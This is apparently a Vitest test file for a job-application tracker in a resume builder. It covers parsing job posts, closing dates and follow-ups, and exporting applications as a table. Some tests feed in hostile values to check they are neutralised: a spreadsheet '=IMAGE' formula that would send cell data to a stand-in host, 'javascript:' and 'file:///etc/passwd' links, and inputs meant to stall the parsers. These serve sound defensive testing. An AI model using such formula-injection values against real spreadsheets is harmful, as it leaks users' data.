import { readFileSync } from 'node:fs'
import { join } from 'node:path'
import { describe, expect, it } from 'vitest'
import { applicationTable, applicationName, closesWhen, closingSoon, daysSince, emptyJob, isApplication, needsFollowUp, sentLabel, sentOn, webLink, withStatus } from '../src/shared/resume/job'
import { applyAddress } from '../src/shared/resume/byMail'
import { extractKeywords } from '../src/shared/resume/jd'
import { closingDay, justPost, readPost } from '../src/shared/resume/readPost'
import { fileText, parseResume, resumeLosses } from '../src/shared/resume/parse'
import { sampleFor } from '../src/shared/resume/samples'
import type { JobInfo } from '../src/shared/resume/types'

const now = new Date(2026, 11, 24, 9)

describe('job applications', () => {
  it('counts calendar days', () => {
    expect(daysSince('2026-12-24', now)).toBe(0)
    expect(daysSince('2026-12-17', new Date(2026, 11, 24, 0, 1))).toBe(7)
    expect(daysSince('', now)).toBeNull()
  })
  it('asks for a follow-up after a week of silence, only while waiting', () => {
    const j = { ...emptyJob(), company: 'Acme', status: 'sent' as const, sent: '2026-12-17' }
    expect(needsFollowUp(j, now)).toBe(true)
    expect(needsFollowUp({ ...j, sent: '2026-12-18' }, now)).toBe(false)
    expect(needsFollowUp({ ...j, status: 'interview' }, now)).toBe(false)
    expect(needsFollowUp({ ...j, sent: '' }, now)).toBe(false)
  })
  it('dates it the day it is sent, and keeps a date already there', () => {
    expect(withStatus(emptyJob(), 'sent', now).sent).toBe('2026-12-24')
    expect(withStatus({ ...emptyJob(), status: 'sent', sent: '2026-12-01' }, 'interview', now).sent).toBe('2026-12-01')
    expect(withStatus(emptyJob(), 'preparing', now).sent).toBe('')
  })
  it('reads who is wanted in a recruiter’s mail, not who sent it', () => {
    const mail = (sign: string, text = 'I came across your resume on Indeed and think you would be a great fit for a Medical Assistant position at Cedar Clinic in Reno, NV.'): string => `Hi Dana,\n\n${text}\n\nAre you available for a call this week?\n\n${sign}`
    for (const sign of ['Thanks,\nTom Beck\nTalent Acquisition Specialist | Cedar Clinic', 'Best regards\nTom Beck\nSenior Recruiter\nOrbit Staffing\n(303) 555-0142', 'Thanks & Regards,\nPriya N\nHR Executive'])
      expect(readPost(mail(sign)), sign).toEqual({ role: 'Medical Assistant', company: 'Cedar Clinic' })
    expect(readPost(mail('Kind regards,\nTom Beck\nHead of People\nHarbor House', 'We are looking for a Line Cook to join our kitchen.'))).toEqual({ role: 'Line Cook', company: 'Harbor House' })
  })
  it('forgets the day of one that was marked sent by mistake', () => {
    const later = new Date(2026, 11, 29)
    const back = withStatus(withStatus(emptyJob(), 'sent', now), 'preparing', now)
    expect([sentOn(back), sentLabel(back, later), applicationTable([back]).text.includes('2026')]).toEqual(['', '', false])
    expect(withStatus(back, 'sent', later)).toEqual({ ...emptyJob(), status: 'sent', sent: '2026-12-29' })
    // "Preparing" was the slip, and is put right at once.
    const slip = withStatus({ ...emptyJob(), status: 'sent', sent: '2026-12-01' }, 'preparing', later)
    expect(withStatus(slip, 'sent', later)).toEqual({ ...emptyJob(), status: 'sent', sent: '2026-12-01' })
    const doc = { format: 'resume-builder' as const, version: 1 as const, template: 'classic', font: null, data: sampleFor('classic') }
    expect(parseResume(fileText({ ...doc, job: slip }), ['classic'])!.job).toEqual(slip)
  })
  it('knows when one closes, as long as it is not sent', () => {
    const j = { ...emptyJob(), company: 'Acme', closes: '2026-12-26' }
    expect([closingSoon(j, now), closesWhen(j, false, now)]).toEqual([true, 'Closes on Sat, Dec 26'])
    expect(closesWhen({ ...j, closes: '2026-12-25' }, false, now)).toBe('Closes tomorrow')
    expect(closesWhen({ ...j, closes: '2026-12-24' }, false, now)).toBe('Closes today')
    expect([closingSoon({ ...j, closes: '2026-12-28' }, now), closingSoon({ ...j, closes: '2026-12-23' }, now)]).toEqual([false, false])
    expect(closesWhen({ ...j, closes: '2026-12-20' }, true, now)).toBe('Closed on Sun 20 Dec')
    expect([closingSoon({ ...j, status: 'sent' }, now), closesWhen({ ...j, status: 'sent' }, false, now), closesWhen({ ...j, closes: undefined }, false, now)]).toEqual([false, '', ''])
  })
  it('a pasted post alone is not an application', () => {
    expect(isApplication({ ...emptyJob(), post: 'We need Go' })).toBe(false)
    expect(isApplication({ ...emptyJob(), company: 'Acme' })).toBe(true)
    expect(isApplication(undefined)).toBe(false)
  })
  it('knows a web address from a note about where the post was', () => {
    expect(webLink('https://jobs.example.com/123?src=li#apply')).toBe('https://jobs.example.com/123?src=li#apply')
    expect(webLink(' www.example.com/careers ')).toBe('https://www.example.com/careers')
    for (const x of ['', 'LinkedIn', 'from Ana, 2.5 days', 'javascript:alert(1)', 'file:///etc/passwd', 'ana@example.com']) expect(webLink(x)).toBeNull()
  })
  it('makes a safe file name', () => {
    expect(applicationName('Acme / EU', '..Lead: Data')).toBe('Acme - EU – Lead- Data')
    expect(applicationName('', 'Engineer')).toBe('Engineer')
  })
  it('is saved with the resume, and junk is cleaned', () => {
    const d = { format: 'resume-builder' as const, version: 1 as const, template: 'classic', font: null, job: { ...emptyJob(), company: 'Acme', closes: '2027-01-18', post: 'x'.repeat(20000) }, data: sampleFor('classic') }
    expect(parseResume(JSON.stringify(d), ['classic'])).toEqual(d)
    expect(resumeLosses(JSON.stringify({ ...d, job: { ...d.job, post: 'x' } }), ['classic'])).toEqual([])
    expect(parseResume(JSON.stringify({ ...d, job: { status: 'hired', sent: 'soon' } }), ['classic'])?.job).toBeUndefined()
  })
})

describe('company and job title from a post', () => {
  const cases: [string, string, string][] = [
    ['Senior Backend Engineer, Payments\n\nNorthwind is hiring a Senior Backend Engineer to own payments.', 'Northwind', 'Senior Backend Engineer, Payments'],
    ['Platform Engineer at Acme Robotics\nRemote', 'Acme Robotics', 'Platform Engineer'],
    ['Registered Nurse (Full-time)\nAbout St. Mary Health\nWe care for people.', 'St. Mary Health', 'Registered Nurse'],
    ['Company: Globex\nJob title: Marketing Manager\nLocation: Berlin', 'Globex', 'Marketing Manager'],
    ['About the job\nWe are looking for a designer to join us. This is a great role.', '', ''],
    ['About us\nThe team is hiring. Our company is looking for people.', '', ''],
    ['Go, Kafka, Kubernetes', '', ''],
    ['', '', '']
  ]
  for (const [post, company, role] of cases) it(role || post.slice(0, 20) || 'empty', () => expect(readPost(post)).toEqual({ company, role }))
})

describe('company and job title from whole posts', () => {
  const posts: Record<string, [string, string]> = {
    'store-manager': ['Bramble & Rook', 'Store Manager'],
    'med-surg-nurse': ['Tamarack Lake Medical Center', 'Registered Nurse (RN)'],
    'maths-teacher': ['Ashdown Vale Academy', 'Teacher of Mathematics'],
    'staff-accountant': ['Harwick Lumber & Supply', 'Staff Accountant'],
    'warehouse-lead': ['Caldermoor Freight & Storage', 'Warehouse Team Lead'],
    'marketing-coordinator': ['Juniper Row Dental', 'Marketing Coordinator'],
    'customer-support': ['Inkwren', 'Customer Support Representative'],
    'civil-engineer': ['Tolland & Reyes Engineering', 'Civil Engineer II (Land Development)'],
    'software-developer': ['Clovermill Systems', 'Software Developer'],
    'executive-assistant': ['Marlowe Quay Partners', 'Executive Assistant to the CEO'],
    'care-uk': ['Rosemount Lodge Care Home', 'Care Assistant'],
    'data-entry': ['Ottaway Medical Billing', 'Data Entry Clerk'],
    electrician: ['Redfern Electric', 'Journeyman Electrician'],
    'admin-uk': ['Pennard & Lyle Solicitors', 'Office Administrator'],
    cook: ['The Tin Heron', 'Line Cook'],
    driver: ['Prairie Star Logistics', 'CDL A Truck Driver'],
    // Names no company, so none is guessed.
    onepara: ['', 'Junior Data Engineer']
  }
  for (const [name, [company, role]] of Object.entries(posts)) it(name, () => expect(readPost(readFileSync(join(__dirname, 'fixtures/posts', `${name}.txt`), 'utf8'))).toEqual({ company, role }))
})

describe('company and job title the way job sites lay them out', () => {
  const text = 'You will greet guests and keep the floor tidy. We offer paid training.'
  const pages: Record<string, [post: string, company: string, role: string]> = {
    'Indeed, with its hidden words': [`Shift Supervisor- job post\nMapleway Coffee\n3.4\n3.4 out of 5 stars\nAustin, TX 78701\n$19 - $22 an hour - Full-time\nFull job description\n${text}`, 'Mapleway Coffee', 'Shift Supervisor'],
    'LinkedIn, copied from the top of the page': [
      `0 notifications\nSkip to main content\nHome\nMy Network\nJobs\nMessaging\nOrrin Vale\nShare\nShow more options\nTeam Member\nLeeds, England, United Kingdom · 2 weeks ago · Over 100 people clicked apply\nPromoted by hirer · Responses managed off LinkedIn\nPart-time\nApply\nSave\nSave Team Member  at Orrin Vale\nAbout the job\n${text}`,
      'Orrin Vale',
      'Team Member'
    ],
    'LinkedIn, not signed in': [`Parts Counter Associate\nTolliver Auto Boston, MA\n2 weeks ago Over 200 applicants\nSee who Tolliver Auto has hired for this role\nApply\n${text}`, 'Tolliver Auto', 'Parts Counter Associate'],
    'Glassdoor, employer first': [`Fennwick & Sons\n3.9\nWarehouse Associate\nChicago\n$40K - $48K (Employer est.)\nEasy Apply\n${text}`, 'Fennwick & Sons', 'Warehouse Associate'],
    'a title without a job word': [`Selling and Support, Evenings\nMarrowby's\n\n${text}`, "Marrowby's", 'Selling and Support, Evenings'],
    'an employer with a job in its name': [`RN Pre-Admission Testing\nDoctors Hospital of Elmwood\n\n${text}`, 'Doctors Hospital of Elmwood', 'RN Pre-Admission Testing'],
    'an employer that ends in people': [`Billing Clerk\nCalder Medical Associates, LLC\nDenver, CO\n${text}`, 'Calder Medical Associates', 'Billing Clerk'],
    'a small first letter': [`Field Technician\neVantra\nRemote\n${text}`, 'eVantra', 'Field Technician'],
    'pay in the title': [`Travel Nurse - $2,150/wk - $2,400/wk\nHollowell Staffing\n\n${text}`, 'Hollowell Staffing', 'Travel Nurse'],
    'a season before the job': [`Summer 2027 - Materials Engineering Co-op\nBrandt Vacuum\n\n${text}`, 'Brandt Vacuum', 'Materials Engineering Co-op'],
    'an employer in the text only': [`Line Cook\n${text} At Juniper & Ash, everyone eats together. Juniper & Ash is an equal opportunity employer.`, 'Juniper & Ash', 'Line Cook'],
    // What stands under a title is often a town, a department or a button.
    'a career page': [`Store Manager\nAustin, TX /\nStore Operations /\nFull-time /\nApply for this job\n${text}`, '', 'Store Manager'],
    'a department': [`Account Manager\nCustomer Success\nManchester\n${text}`, '', 'Account Manager'],
    'details with labels': [`Program Analyst\nApply\nlocations\nRichmond, VA\ntime type\nFull time\nposted on\nPosted 3 Days Ago\njob requisition id\nR12345\n${text}`, '', 'Program Analyst'],
    'a heading': [`Bookkeeper\nPosition Summary\n${text}`, '', 'Bookkeeper'],
    'text alone': [`Our Goal\n${text}`, '', '']
  }
  for (const [name, [post, company, role]] of Object.entries(pages)) it(name, () => expect(readPost(post)).toEqual({ company, role }))
})

describe('a post with something else where the title and the employer stand', () => {
  it('takes the name with its legal form over what they do', () => {
    expect(readPost('WALK-IN DRIVE\nMeridian Precision Pvt. Ltd.\nCNC machining for the auto industry\nCNC Operator\nExperience: 1 - 4 years\nSalary: 18,000 - 26,000 per month')).toEqual({ company: 'Meridian Precision', role: 'CNC Operator' })
    // Without one it stays open.
    expect(readPost('WALK-IN DRIVE\nMeridian Precision\nCNC machining for the auto industry\nCNC Operator\nExperience: 1 - 4 years').company).toBe('')
  })
  it('takes “title at company” over a text at its word', () => {
    const text = '\n\nBe part of something new\nWe have a plan for the next ten years, and want kind people for it.\n\nWhat you bring\n- Two years of experience'
    for (const [line, company, role] of [
      ['Office Manager at Harbor House, Inc.', 'Harbor House', 'Office Manager'],
      ['Product Manager, FP&A at o9 Solutions, Inc.', 'o9 Solutions', 'Product Manager, FP&A'],
      ['Job Application for Line Cook at The Copper Kettle', 'The Copper Kettle', 'Line Cook'],
      ['SAP ABAP with Workflow @ Lakewood Technologies Pvt. Ltd.', 'Lakewood Technologies', 'SAP ABAP with Workflow'],
      ['Field Technician at AT&T', 'AT&T', 'Field Technician']
    ])
      expect(readPost(line + text), line).toEqual({ company, role })
    // The employer has a line of its own.
    expect(readPost(`Attorney at Law\nHart & Lowe LLP${text}`)).toEqual({ company: 'Hart & Lowe', role: 'Attorney at Law' })
    expect(readPost(`Store Manager @ Riverside\nCopper Kettle Ltd${text}`).company).toBe('Copper Kettle')
    // Neither a title nor a name.
    for (const line of ['Join us at Harbor House', 'Life at Harbor House', 'Nurse at night', 'See yourself at Harbor House']) expect(readPost(line + text).role, line).not.toMatch(/Join|Life|See/)
  })
  it('has no title rather than a duty', () => {
    for (const duty of ['Develop annual sales strategy and goals', 'Providing exceptional customer service in person, over the phone and by email', 'Clean residents’ rooms and shared areas'])
      expect(readPost(`${duty}\nKeep the records up to date\n\nRequirements\n- Two years of experience`).role, duty).toBe('')
    for (const duty of ['Close sales effectively by working closely with the team', 'Transport crew members safely to where they start', 'Schedule visits with our service staff']) expect(readPost(`${duty}\nKeep the records up to date\n\nRequirements\n- Two years of experience`).role, duty).toBe('')
    for (const title of ['Support worker for young people', 'Early years teaching assistant', 'Customer service advisor – late shifts', 'Leading hand fitter and welder']) expect(readPost(`${title}\nHarbor House\nBristol\n\nWe are looking for somebody kind.`).role, title).not.toBe('')
  })
  it('cuts nothing off a name', () => {
    const text = '\n\nAbout the role\nYou will help our customers and keep the place tidy. You need to be friendly and on time.'
    const [shop, home] = ['Shop Assistant', 'Housekeeper']
    for (const [post, company, role] of [
      ['Shop Assistant\nCo-op\nLeeds, LS1\n£12.60 per hour', 'Co-op', shop],
      ['Company: Co-op\nPosition: Shop Assistant\nLocation: Leeds', 'Co-op', shop],
      ['Shop Assistant at Co-op\nLeeds', 'Co-op', shop],
      ['Housekeeper\nPrivate Household\nBoston, MA', 'Private Household', home],
      ['Housekeeper\nCo. Coffee\nLeeds', 'Co. Coffee', home],
      // Nor leaves the town or the pay on it.
      ['Shop Assistant at Copper Kettle in Bristol\n£12.21 an hour', 'Copper Kettle', shop],
      ['Shop Assistant at Harbor Market $17/hr\nSalem, OR', 'Harbor Market', shop],
      ['Shop Assistant at Harbor House £32k\nLeeds', 'Harbor House', shop]
    ])
      expect(readPost(post + text), post).toEqual({ company, role })
  })
  it('takes no headline for the title, and no hours for the employer', () => {
    for (const h of ['Exciting Opportunity at Harbor House', 'Off Campus Drive at Harbor House', 'Current Vacancies at Harbor House']) expect(readPost(`${h}\nPosition: Sales Manager\nLocation: Pune\nExperience: 3-5 years\n\nYou will lead a team of ten and visit customers.`), h).toEqual({ company: 'Harbor House', role: 'Sales Manager' })
    expect(readPost('Walk-in Drive\nCedar Foods Pvt. Ltd.\nSales Executive\n5th January, 10 am to 2 pm\nVenue: 12, Lake Road, Pune\nContact: 98765 43210')).toEqual({ company: 'Cedar Foods', role: 'Sales Executive' })
    expect(readPost('Waiting staff for busy restaurant\nHarbor House\nLeeds\n\nYou will look after our guests.')).toEqual({ company: 'Harbor House', role: 'Waiting staff for busy restaurant' })
  })
  it('knows the employer on a card by its place, whatever it is called', () => {
    const card = '4.1\n(212 Reviews)\n2 - 5 years\n₹ 3-4.5 Lacs P.A.\nPune\n\nJob description\nYou will keep records and answer mail.'
    expect(readPost(`Back Office\nBaker Harbor\n${card}`)).toEqual({ company: 'Baker Harbor', role: 'Back Office' })
    expect(readPost(`Java Fullstack\nHead Infotech\n${card}`)).toEqual({ company: 'Head Infotech', role: 'Java Fullstack' })
  })
  it('never calls a company by its legal form or by a duty', () => {
    expect(readPost('Java Developer\nLtd. Lakewood India\nPune\n2-4 years').company).toBe('Lakewood India')
    expect(readPost('Agile Coach\nSolve complex problems\nBoston, MA').company).toBe('')
  })
})

describe('a town under the title', () => {
  const agency = 'Our client supports adults with learning disabilities. You will help with personal care and medication.\n\nRedwell Recruitment is acting as an Employment Agency in relation to this vacancy.'
  it('is no employer', () => {
    for (const town of ['Hull', 'Milton Keynes', 'Reading', 'Wolverhampton', 'St Albans', 'Geelong', 'Wagga Wagga', 'Kelowna', 'St. Catharines', 'Eugene', 'Satara', 'Gandhinagar', 'United States']) {
      for (const under of [town, `${town}\n£12.50 an hour`]) expect(readPost(`Support Worker\n${under}\n\n${agency}`), under).toMatchObject({ role: 'Support Worker', company: expect.not.stringContaining(town) })
      expect(readPost(`Support Worker - ${town}\n\n${agency}`).role, town).toBe('Support Worker')
    }
  })
  it('leaves the employer beside it alone', () => {
    for (const top of ['Support Worker\nRosebank House, Hull', 'Support Worker\nRosebank House – Hull', 'Support Worker\nRosebank House\nHull', 'Rosebank House\nSupport Worker\nHull', 'Support Worker at Rosebank House, Hull', 'Support Worker, Hull\nRosebank House'])
      expect(readPost(`${top}\n\nYou will help with personal care and medication.`), top).toEqual({ role: 'Support Worker', company: 'Rosebank House' })
  })
  it('doesn’t make the work of the agency a skill', () => {
    expect(extractKeywords(`Support Worker\nHull\n\n${agency}`).map((k) => k.name)).not.toContain('recruiting')
  })
})

describe('a post of one line, as in a chat', () => {
  it('has only the job in its title', () => {
    for (const [post, role] of [
      ['Urgently required *Science Teacher* for class 6-8 in Lucknow. B.Ed compulsory. Salary 18-22k. Contact 98765 43210', 'Science Teacher'],
      ['Required Accountant with 2 yrs exp in Tally & GST for a CA firm in Indore. Sal 20k. Send CV on 98765 43210', 'Accountant'],
      ['Hiring!! Delivery Boys needed in Andheri East. Bike must. 15-20k + petrol. Call 98765 43210', 'Delivery Boys'],
      ['Need 2 waiters and 1 cook for restaurant in Koramangala. Food & stay provided. WhatsApp 98765 43210', 'waiters'],
      ['Kitchen Porter needed asap – The Blue Door, Leeds LS1. £12.50ph, 30 hrs. Call Marek 07700 900123', 'Kitchen Porter'],
      ['Weekend barista wanted, Copper Kettle Café, Deansgate. Experience preferred. Pop in with your CV', 'Weekend barista'],
      ['NOW HIRING: Line Cooks & Dishwashers! Rosie’s Diner, 412 Main St. Apply in person 2-4pm.', 'Line Cooks & Dishwashers'],
      ['Now hiring CNAs – all shifts. $19-22/hr. Maple Ridge Nursing Home. Apply: maple.example/jobs', 'CNAs'],
      ['Labourers wanted for a site in Parramatta, start Monday. White card a must. $38/h. Call Dave 0491 570 156', 'Labourers'],
      ['Mega Walk-in Drive || Customer Support Executive || Orbit Connect\nDate: 4 Jan 2027\nVenue: Sector 62, Noida', 'Customer Support Executive'],
      ['We are hiring a Receptionist for Harbor Dental in Portland\n\nAnswer the phones and greet patients.', 'Receptionist'],
      ['Now hiring Line Cooks for The Alder Room\n\nResponsibilities\n- Prepare sauces', 'Line Cooks'],
      ['We are now hiring Teachers for the 2027 school year\n\nSend your CV by Friday.', 'Teachers'],
      ['We are hiring Java Developers with Spring Boot experience\n\nSend your CV by Friday.', 'Java Developers'],
      ['We are hiring for our Pune branch!\n\n1. Relationship Manager\n2. Branch Operations Executive\n\nShare CV: hr@bluefinance.example', 'Relationship Manager'],
      ['Position: Accountant required for our Pune office\nSalary: 25k\nSend CV: hr@bluefinance.example', 'Accountant']
    ])
      expect(readPost(post).role, post).toBe(role)
    expect(readPost('Opening for Staff Nurse (GNM/BSc) at Sunrise Hospital, Coimbatore. Freshers can apply. Mail: hr@sunrise.example')).toEqual({ company: 'Sunrise Hospital', role: 'Staff Nurse' })
  })
  it('has no title where it names no job', () => {
    expect(readPost('Need 3 boys for shop in Karol Bagh. 10k and food, start from Monday. Call 98765 43210').role).toBe('')
    expect(readPost('Well versed in reports and the tools we use. Good with numbers and with people. Fluent English.\n\nPreferred working knowledge of Excel').role).toBe('')
  })
  it('is none of the titles that have a full stop or such a word in them', () => {
    for (const title of ['Sr. Accountant', 'Special Ed. Teacher', 'Asst. Manager, Front Office', 'Associate Director, U.S. Market Research', 'Registered Nurse (License Required)', 'Accounts Receivable Coord. I'])
      expect(readPost(`${title}\nCopperleaf Foods\n\nYou will work with a small team and report to the owner.`).role, title).toBe(title)
  })
})

describe('the last day to apply', () => {
  const day = (post: string, dayFirst = false): string => closingDay(post, dayFirst, new Date(2026, 11, 26))
  it('is read however it is written', () => {
    for (const l of ['Closing date: 9am, Monday 18 January', 'Applications close 11:59pm AEDT, Monday 18 January 2027', 'Applications close on 18th January 2027', 'Apply by January 18, 2027.', 'Application deadline: 2027-01-18', 'Deadline to Apply 01/18/2027', 'Posting Closes 01/18/27', 'Closing date\n18 January 2027', 'The application window is anticipated to close on Jan. 18', 'Applications must be received by 5pm on Monday, January 18', 'Open and closing dates: 1/4/27 - 1/18/27'])
      expect(day(`Office Manager\nCedar Clinic\n\n${l}\nWe open at 9.`), l).toBe('2027-01-18')
  })
  it('is read from a sentence about applying too', () => {
    for (const l of ['To apply, use our careers site by January 18, 2027.', 'Please submit your résumé and cover letter by 5 pm on January 18.', 'Send your resume to jobs@cedar.example by Monday, January 18.', 'For full consideration, please submit materials by January 18, 2027.', 'Applications received by January 18, 2027 will be read first.', 'We will accept applications for the role until January 18, 2027.', 'If you wish to apply, email your CV and a writing sample to Ana Ruiz no later than 6pm EST on January 18, 2027.'])
      expect(day(`Office Manager\nCedar Clinic\n\nWe open at 9. ${l}`), l).toBe('2027-01-18')
    for (const l of ['You must finish your degree by January 18, 2027.', 'Sign-on bonus for offers accepted prior to January 18, 2027.', 'We review applications starting January 18, 2027.', 'Apply today. Training is done by January 18, 2027.', 'Lead the project through January 18, 2027.']) expect(day(l), l).toBe('')
  })
  it('follows the country where the numbers could mean two days', () => {
    expect(day('Closing date: 03/02/2027')).toBe('2027-03-02')
    expect(day('Closing date: 03/02/2027', true)).toBe('2027-02-03')
    expect(day('Closing date: 18/01/2027')).toBe('2027-01-18')
  })
  it('takes the next one there is where the year is left out, or one just gone', () => {
    expect(day('Closing date: 18 December')).toBe('2026-12-18')
    expect(day('Closing date: 3 March')).toBe('2027-03-03')
  })
  it('is not any other date', () => {
    for (const l of ['Start date: January 18, 2027', 'Closing shifts from January 18', 'Open until filled. Review begins January 18, 2027', 'We work to tight deadlines. Founded January 18, 2027', 'Closing date: 31 February 2027', 'Closing date: 1 January 2099', 'Our store closes at 9 pm', 'Deadline: photos taken before January 18, 2027', '']) expect(day(l), l).toBe('')
  })
})

describe('a whole page copied with the post in it', () => {
  const post = 'We run nine coffee shops.\n\nWhat you will do\n- Open and close the shop\n- Train new baristas\n\nWhat you bring\n- 2 years behind a bar\n- ServSafe'
  const linkedin = `0 notifications total\nSkip to main content\nHome\nMy Network\nJobs\nMessaging\nNotifications\nMe\nFor Business\nMapleway Coffee\nShare\nShow more options\nShift Supervisor\nAustin, TX · 2 weeks ago · Over 100 people clicked apply\nPromoted by hirer · Responses managed off LinkedIn\n$19/hr - $22/hr\n Part-time\nApply\nSave\nSave Shift Supervisor  at Mapleway Coffee\nHow your profile and resume fit this job\nAbout the job\n${post}\nSet alert for similar jobs\nAbout the company\nMapleway Coffee\n12,345 followers\nMore jobs\nData Engineer\nNorthwind\nPython, SQL and Airflow\nLinkedIn Corporation © 2026`
  const indeed = `Skip to main content\nHome\nCompany reviews\nFind salaries\nSign in\nEmployers / Post Job\nShift Supervisor- job post\nMapleway Coffee\n3.4\n3.4 out of 5 stars\nAustin, TX 78701\n$19 - $22 an hour - Part-time\nApply now\nJob details\nPay\n$19 - $22 an hour\nJob type\nPart-time\nFull job description\n${post}\nReport job\nHiring Lab\nCareer advice\nBrowse jobs`
  it('keeps the post, the title, the employer and the facts', () => {
    expect(justPost(linkedin)).toBe(`Shift Supervisor\nMapleway Coffee\nAustin, TX · $19/hr - $22/hr · Part-time\n\n${post}`)
    expect(justPost(indeed)).toBe(`Shift Supervisor\nMapleway Coffee\nAustin, TX 78701 · $19 - $22 an hour - Part-time · $19 - $22 an hour · Part-time\n\n${post}`)
    for (const page of [linkedin, indeed]) expect(readPost(justPost(page))).toEqual({ company: 'Mapleway Coffee', role: 'Shift Supervisor' })
  })
  it('leaves a post alone that was copied by itself', () => {
    for (const own of [`Shift Supervisor\nMapleway Coffee\n\n${post}`, `Shift Supervisor\nMapleway Coffee · Austin, TX\n\nAbout the job\n${post}`, post, '', 'One line']) expect(justPost(own)).toBe(own)
    expect(justPost(justPost(linkedin))).toBe(justPost(linkedin))
  })
  it('cuts off what a career page adds below', () => {
    expect(justPost(`Shift Supervisor\nMapleway Coffee\n\n${post}\nApply for this job\n* indicates a required field\nFirst Name\nLast Name`)).toBe(`Shift Supervisor\nMapleway Coffee\n\n${post}`)
  })
})

describe('the list as a table', () => {
  const job = (over: Partial<JobInfo>): JobInfo => ({ ...emptyJob(), ...over })
  it('has one line for each, whatever is in the notes', () => {
    const { html, text } = applicationTable([
      job({ company: 'Cedar & Co', role: 'Office Manager', status: 'sent', sent: '2026-12-02', followed: '2026-12-10', interview: '2026-12-15', link: 'example.com/jobs/1', notes: 'Spoke to\tDana.\nCalls back <Friday>.' }),
      job({ company: 'Harbor', status: 'preparing', link: 'from Ana' })
    ])
    expect(text).toBe(
      'Company\tRole\tStatus\tSent\tFollowed up\tInterview\tJob post\tNotes\n' +
        'Cedar & Co\tOffice Manager\tSent\t2026-12-02\t2026-12-10\t2026-12-15\thttps://example.com/jobs/1\tSpoke to Dana. Calls back <Friday>.\n' +
        'Harbor\t\tPreparing\t\t\t\tfrom Ana\t\n'
    )
    expect(html).toContain('<td>Cedar &amp; Co</td>')
    expect(html).toContain('<td>Spoke to Dana. Calls back &lt;Friday&gt;.</td>')
    expect(html.match(/<tr>/g)).toHaveLength(3)
  })
  it('says when one closes, where one does', () => {
    const { text } = applicationTable([job({ company: 'Cedar', closes: '2027-01-18' }), job({ company: 'Harbor', status: 'sent', sent: '2026-12-20', closes: '2027-01-10' })])
    expect(text.split('\n').map((l) => l.split('\t').slice(0, 5).join('|'))).toEqual(['Company|Role|Status|Closes|Sent', 'Cedar||Preparing|2027-01-18|', 'Harbor||Sent||2026-12-20', ''])
  })
  it('holds nothing a spreadsheet would run', () => {
    const { html, text } = applicationTable([job({ company: ' =IMAGE("https://x.example/?"&A1)', role: '@SUM(1)', notes: '- called back\n+1 555 0100', link: '=1' })])
    const cells = text.split('\n')[1].split('\t')
    expect(cells.filter((c) => /^[=+\-@]/.test(c))).toEqual([])
    expect(cells[0]).toBe('\'=IMAGE("https://x.example/?"&A1)')
    expect(cells[7]).toBe("'- called back +1 555 0100")
    expect(html).not.toMatch(/<td>[=+\-@]/)
    // Read the way a spreadsheet does: quotes around a cell come off, then what is left counts.
    const read = (c: string): string => (/^"(?:[^"]|"")*"$/.test(c) ? c.slice(1, -1).replace(/""/g, '"') : c)
    for (const name of ['"=IMAGE(""https://x.example/?""&A1)"', '"=1"', "'=1", '" =1"', '\uFF1D1', '"-1"']) {
      const cell = applicationTable([job({ company: name })]).text.split('\n')[1].split('\t')[0]
      expect(read(cell)).toMatch(/^'/)
    }
    const quote = '"Great fit", said Dana'
    expect(read(applicationTable([job({ notes: quote })]).text.split('\n')[1].split('\t')[7])).toBe(quote)
  })
})

describe('a post made to keep the app busy', () => {
  it('is read at once, whatever runs on for pages in it', () => {
    for (const sign of [' ', '*', '\u{1F525}', '-', '.', 'a ', '\n']) {
      const post = `Driver\nHarbor House\n\nCDL${sign.repeat(60000)}x`
      const start = performance.now()
      readPost(post)
      extractKeywords(post)
      applyAddress(post)
      expect(performance.now() - start, JSON.stringify(sign)).toBeLessThan(1500)
    }
  })
})
